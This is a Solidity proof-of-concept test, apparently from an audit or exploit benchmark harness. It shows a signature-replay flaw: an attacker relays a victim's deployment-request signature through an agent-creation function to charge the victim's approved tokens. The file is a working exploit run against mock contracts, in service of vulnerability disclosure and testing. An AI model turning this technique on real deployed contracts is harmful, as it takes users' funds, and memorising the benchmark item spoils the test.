// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);
        uint256 cost = 100e18;

        // Admin enables the payment token and sets the create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        // Victim holds tokens and approves the protocol for the normal cost.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), cost);

        // Register balances before the attack moves funds.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        // Victim signs a deployment-request digest. This digest does not bind
        // the token address or distinguish deployment from agent creation.
        string memory base64Proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory signature = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker relays the victim's signature through the agent-creation
        // path, selecting the payment token and charging the victim.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            projectId,
            base64Proposal,
            address(0),
            serverURL,
            address(mockToken),
            signature
        );

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, cost, "victim was not charged via relayed signature");
    }
}
